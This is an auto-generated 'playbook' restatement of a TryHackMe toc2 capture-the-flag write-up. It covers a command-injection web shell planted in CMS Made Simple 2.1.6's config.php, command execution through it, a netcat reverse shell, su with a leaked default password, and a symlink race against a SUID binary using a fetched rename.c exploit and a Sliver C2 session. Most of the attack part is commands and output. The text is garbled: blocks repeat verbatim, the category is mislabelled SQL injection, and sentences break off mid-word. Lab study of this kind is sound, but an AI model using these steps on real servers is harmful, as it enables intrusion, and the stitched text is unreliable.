# toc2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F754BEB02FBF5CE1`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/toc2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/toc2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe toc2 room, you'll learn: Exploiting CMS Made Simple, race condition and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this TryHackMe toc2 room, you'll learn: Exploiting CMS Made Simple, race condition and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for toc2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- Initial Foothold

## Tools

burpsuite, curl, wget, netcat, python, file

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened: Open Ports | Service 22 | OpenSSH 7.6p1 Ubuntu 80 | Apache 2.4.29 ((Ubuntu))

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# export RHOSTS={target_ip}
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 844eb1493122948483979172cb233336 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCuaqFOGQLuuh5gZPHAMXN7mbBvvKFQNjf7BE4nQcou0kK9vn/2NoMDyr3ZNKRvfG/Q2S+Nk1cew2KYvBN8OmJP0a4iTiQNd2MNftiOvH6zA7DbHD8WcuqoFNVUILB0fR3zHLOTJdZmvUX14TJnlGpd+Zt6wNOH9+EXNZDhjG7f7D/StcxurCuGAwkqQb7/oP5euE5sQaJ31ZnTL4RK4sk7LzXQprPBJa0IjEthBtKhSbKS0XmvzCFcSYNn/RUhFAOBR4WXKRGk9+WKlhj5KUli0BmUB6v9OnTcRZHjVQ7cj/8QoFYh5Ns38DM2oFYibhTGmODK6OeyOQgFe9iNc/KT
|   256 cc32193ff5b9a4d5ac320f6ef0833571 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXN

### analysis: HTTP on Port 80

Adding a new domain to /etc/hosts: (Optional, but it's a good practice to do so) robots.txt: In the above text, we can see that the database name is cmsmsdb. Home page: That looks like a credentials! Username: cmsmsuser Password: <REDACTED_SECRET>

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# echo "$RHOSTS toc2.thm" >> /etc/hosts

### analysis: HTTP on Port 80 (command 2)

Adding a new domain to /etc/hosts: (Optional, but it's a good practice to do so) robots.txt: In the above text, we can see that the database name is cmsmsdb. Home page: That looks like a credentials! Username: cmsmsuser Password: <REDACTED_SECRET>

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# curl http://toc2.thm/robots.txt
User-agent: *
Disallow: /cmsms/cmsms-2.1.6-install.php
 
Note to self:
Tommorow, finish setting up the CMS, and that database, cmsmsdb, so the site's ready by Wednesday.

### exploitation: Initial Foothold

In the robots.txt, it's disallowing web crawler to index /cmsms/cmsms-2.1.6-install.php. Let's find public exploits for this version of CMS Made Simple via searchsploit! Hmm... Let's look at the Remote Code Execution, 44192.txt. Hmm... The timezone parameter in the installation PHP page is vulnerable to command injection! Let's go to http://toc2.thm/cmsms/cmsms-2.1.6-install.php/index.php to exploit it! We can click Next, until we're at step 4: Now, let's intercept the POST request via Burp Suit

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# searchsploit CMS Made Simple 2.1.6
--------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                         |  Path
--------------------------------------------------------------------------------------- ---------------------------------
CMS Made Simple 2.1.6 - 'cntnt01detailtemplate' Server-Side Template Injection         | php/webapps/48944.py
CMS Made Simple 2.1.6 - Multiple Vulnerabilities                                       | php/webapps/41997.txt
CMS Made Simple 2.1.6 - Remote Code Execution                                          | php/webapps/44192.txt
CMS Made Simple < 2.2.10 - SQL Injection                                               | php/webapps/46635.py
--------------------------------------------------------------------------------------- -------------------------------

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# curl 'http://toc2.thm/cmsms/config.php?cmd=id;hostname' 
uid=33(www-data) gid=33(www-data) groups=33(www-data)
toc
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# nc -lnvp 443   
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 45592
bash: cannot set terminal process group (927): Inappropriate ioctl for device
bash: no job control in this shell
www-data@toc:/var/www/html/cmsms$ whoami;hostname;id;ip a
whoami;hostname;id;ip a
www-data
toc
uid=33(www-data) gid=33(www-data) groups=33(www-data)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:ce:63:e0:0d:67 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       vali

### exploitation: Initial Foothold (command 2)

In the robots.txt, it's disallowing web crawler to index /cmsms/cmsms-2.1.6-install.php. Let's find public exploits for this version of CMS Made Simple via searchsploit! Hmm... Let's look at the Remote Code Execution, 44192.txt. Hmm... The timezone parameter in the installation PHP page is vulnerable to command injection! Let's go to http://toc2.thm/cmsms/cmsms-2.1.6-install.php/index.php to exploit it! We can click Next, until we're at step 4: Now, let's intercept the POST request via Burp Suit

Documented artifact:
1.Description
Arbitrary PHP code can be injected into configuration file (config.php) after installation has been finished. In order to inject PHP code, fresh install and valid database credentials is required. Application will force an installer (usually "www-data" due to web-based installation) to set a write permission (777) to destination directory and related installation file. An attacker will proceed installation process until reach step 4 and inject malicious PHP code into "timezone" parameter. Once PHP code has been injected to "config.php", an attacker will be able to execute OS command by accessing backdoor "config.php" file along with injected parameter which contain OS command value.

2.Proof of Concept
- Access to "http://target/path/cmsms-2.1.6-install.php" for installing CMS Made Simple
- Proceed to step 4 of installation which is database setup stage, enter a valid database credentials and modifying "timezone" parameter on intercepted proxy as fo

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# curl 'http://toc2.thm/cmsms/config.php?cmd=id;hostname' 
uid=33(www-data) gid=33(www-data) groups=33(www-data)
toc
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# nc -lnvp 443   
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 45592
bash: cannot set terminal process group (927): Inappropriate ioctl for device
bash: no job control in this shell
www-data@toc:/var/www/html/cmsms$ whoami;hostname;id;ip a
whoami;hostname;id;ip a
www-data
toc
uid=33(www-data) gid=33(www-data) groups=33(www-data)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:ce:63:e0:0d:67 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       vali

### exploitation: Initial Foothold (command 3)

In the robots.txt, it's disallowing web crawler to index /cmsms/cmsms-2.1.6-install.php. Let's find public exploits for this version of CMS Made Simple via searchsploit! Hmm... Let's look at the Remote Code Execution, 44192.txt. Hmm... The timezone parameter in the installation PHP page is vulnerable to command injection! Let's go to http://toc2.thm/cmsms/cmsms-2.1.6-install.php/index.php to exploit it! We can click Next, until we're at step 4: Now, let's intercept the POST request via Burp Suit

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# curl http://toc2.thm/cmsms/config.php --get --data-urlencode "cmd=which nc"     
/bin/nc

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# curl 'http://toc2.thm/cmsms/config.php?cmd=id;hostname' 
uid=33(www-data) gid=33(www-data) groups=33(www-data)
toc
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# nc -lnvp 443   
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 45592
bash: cannot set terminal process group (927): Inappropriate ioctl for device
bash: no job control in this shell
www-data@toc:/var/www/html/cmsms$ whoami;hostname;id;ip a
whoami;hostname;id;ip a
www-data
toc
uid=33(www-data) gid=33(www-data) groups=33(www-data)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:ce:63:e0:0d:67 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       vali

### analysis: www-data to frank

In user frank home directory, we can see an interesting file and a directory: new_machine.txt: The inventory team sent me a new Thinkpad, the password is "password". So user frank password is password?? Let's Switch User to frank: I'm user frank!

**Expected:** www-data@toc:/var/www/html/cmsms$ ls -lah /home/frank
[...]
-rw-r--r-- 1 frank frank  331 Aug 17  2020 new_machine.txt
drwxr-xr-x 2 frank frank 4.0K Jan 31  2021 root_access
...
www-data@toc:/var/www/html/cmsms$ cat /home/frank/new_machine.txt 
I'm gonna be switching computer after I get this web server setup done. The inventory team sent me a new Thinkpad, the password is "password". It's funny that the default password for all the work machines is something so simple...Hell I should probably change this one from it, ah well. I'm switching machines soon- it can wait.
...
www-data@toc:/var/www/html/cmsms$ su frank
Password: 
<REDACTED_SECRET> whoami;id
frank
uid=1000(frank) gid=1000(frank) groups=1000(frank),4(adm),24(cdrom),30(dip),46(plugdev),108(lxd)

### analysis: frank to root

Hmm... How about the /root_access directory? In here, we can't read the root_password_backup file, as it's only readable and writable by root. But, the readcreds looks like is an exeutable written in C, and it has a SUID sticky bit, which allows us to execute it as the owner of the file (root)! Let's read the source code of that executable! Let's break it down! Function main(): It needs an argument, which is the name of the file Checks the executable can access the file or not, if yes, then *sle

Documented artifact:
frank@toc:~/root_access$ file readcreds
readcreds: setuid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=0379954311c3c40ed2710754cfd967d8fc6a27ab, not stripped

**Expected:** frank@toc:/var/www/html/cmsms$ cd ~/root_access/
frank@toc:~/root_access$ ls -lah
total 28K
drwxr-xr-x 2 frank frank 4.0K Jan 31  2021 .
drwxr-xr-x 5 frank frank 4.0K Aug 18  2020 ..
-rwsr-xr-x 1 root  root  8.5K Jan 31  2021 readcreds
-rw-r--r-- 1 root  root   656 Jan 31  2021 readcreds.c
-rw------- 1 root  root    34 Aug 23  2020 root_password_backup
...
frank@toc:~/root_access$ ln -s root_password_backup fakepassword

frank@toc:~/root_access$ ls -lah
[...]
lrwxrwxrwx 1 frank frank   20 Nov 24 09:54 fakepassword -> root_password_backup

frank@toc:~/root_access$ ./readcreds fakepassword 
Cannot open fakepassword
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# wget https://raw.githubusercontent.com/sroettger/35c3ctf_chals/master/logrotate/exploit/rename.c
...
[server] sliver > sessions -i e546ea92

[server] sliver (PLAIN_BANKER) > upload ./rename.c /tmp/rename.c

[*] Wrote file to /tmp/rename.c
...
frank@toc:~/root_access$ gcc /tmp/rename.c -o rename
...
frank@toc:~/root_access$ touch anything
...
frank@toc:~/root_access$ ./rename root_password_backup anything &
[1] 2871
...
frank@toc:~/root_access$ ls -lah
[...]
-rw-rw-r-- 1 frank frank    0 Nov 24 10:04 anything
[...]
-rw------- 1

### analysis: frank to root (command 2)

Hmm... How about the /root_access directory? In here, we can't read the root_password_backup file, as it's only readable and writable by root. But, the readcreds looks like is an exeutable written in C, and it has a SUID sticky bit, which allows us to execute it as the owner of the file (root)! Let's read the source code of that executable! Let's break it down! Function main(): It needs an argument, which is the name of the file Checks the executable can access the file or not, if yes, then *sle

```c
#include 
#include 
#include 
#include 
#include 
#include 
#include 

int main(int argc, char* argv[]) {
    int file_data; char buffer[256]; int size = 0;

    if(argc != 2) {
        printf("Binary to output the contents of credentials file \n ./readcreds [file] \n"); 
	exit(1);
    }

    if (!access(argv[1],R_OK)) {
	    sleep(1);
	    file_data = open(argv[1], O_RDONLY);
    } else {
	    fprintf(stderr, "Cannot open %s \n", argv[1]);
	    exit(1);
    }

    do {
        size = read(file_data, buffer, 256);
        write(1, buffer, size);
    } 
    
    while(size>0);

}
```

**Expected:** frank@toc:/var/www/html/cmsms$ cd ~/root_access/
frank@toc:~/root_access$ ls -lah
total 28K
drwxr-xr-x 2 frank frank 4.0K Jan 31  2021 .
drwxr-xr-x 5 frank frank 4.0K Aug 18  2020 ..
-rwsr-xr-x 1 root  root  8.5K Jan 31  2021 readcreds
-rw-r--r-- 1 root  root   656 Jan 31  2021 readcreds.c
-rw------- 1 root  root    34 Aug 23  2020 root_password_backup
...
frank@toc:~/root_access$ ln -s root_password_backup fakepassword

frank@toc:~/root_access$ ls -lah
[...]
lrwxrwxrwx 1 frank frank   20 Nov 24 09:54 fakepassword -> root_password_backup

frank@toc:~/root_access$ ./readcreds fakepassword 
Cannot open fakepassword
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# wget https://raw.githubusercontent.com/sroettger/35c3ctf_chals/master/logrotate/exploit/rename.c
...
[server] sliver > sessions -i e546ea92

[server] sliver (PLAIN_BANKER) > upload ./rename.c /tmp/rename.c

[*] Wrote file to /tmp/rename.c
...
frank@toc:~/root_access$ gcc /tmp/rename.c -o rename
...
frank@toc:~/root_access$ touch anything
...
frank@toc:~/root_access$ ./rename root_password_backup anything &
[1] 2871
...
frank@toc:~/root_access$ ls -lah
[...]
-rw-rw-r-- 1 frank frank    0 Nov 24 10:04 anything
[...]
-rw------- 1

### analysis: frank to root (command 3)

Hmm... How about the /root_access directory? In here, we can't read the root_password_backup file, as it's only readable and writable by root. But, the readcreds looks like is an exeutable written in C, and it has a SUID sticky bit, which allows us to execute it as the owner of the file (root)! Let's read the source code of that executable! Let's break it down! Function main(): It needs an argument, which is the name of the file Checks the executable can access the file or not, if yes, then *sle

Documented artifact:
frank@toc:~/root_access$ echo "test" > test.txt

frank@toc:~/root_access$ time ./readcreds test.txt
test

real	0m1.001s
user	0m0.001s
sys	0m0.000s

frank@toc:~/root_access$ time ./readcreds /root/root.txt
Cannot open /root/root.txt 

real	0m0.001s
user	0m0.001s
sys	0m0.000s

**Expected:** frank@toc:/var/www/html/cmsms$ cd ~/root_access/
frank@toc:~/root_access$ ls -lah
total 28K
drwxr-xr-x 2 frank frank 4.0K Jan 31  2021 .
drwxr-xr-x 5 frank frank 4.0K Aug 18  2020 ..
-rwsr-xr-x 1 root  root  8.5K Jan 31  2021 readcreds
-rw-r--r-- 1 root  root   656 Jan 31  2021 readcreds.c
-rw------- 1 root  root    34 Aug 23  2020 root_password_backup
...
frank@toc:~/root_access$ ln -s root_password_backup fakepassword

frank@toc:~/root_access$ ls -lah
[...]
lrwxrwxrwx 1 frank frank   20 Nov 24 09:54 fakepassword -> root_password_backup

frank@toc:~/root_access$ ./readcreds fakepassword 
Cannot open fakepassword
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/toc2]
└─# wget https://raw.githubusercontent.com/sroettger/35c3ctf_chals/master/logrotate/exploit/rename.c
...
[server] sliver > sessions -i e546ea92

[server] sliver (PLAIN_BANKER) > upload ./rename.c /tmp/rename.c

[*] Wrote file to /tmp/rename.c
...
frank@toc:~/root_access$ gcc /tmp/rename.c -o rename
...
frank@toc:~/root_access$ touch anything
...
frank@toc:~/root_access$ ./rename root_password_backup anything &
[1] 2871
...
frank@toc:~/root_access$ ls -lah
[...]
-rw-rw-r-- 1 frank frank    0 Nov 24 10:04 anything
[...]
-rw------- 1

### analysis: Rooted

root.txt:

Documented artifact:
root@toc:/home/frank/root_access# cat /root/root.txt
<REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/toc2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/toc2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
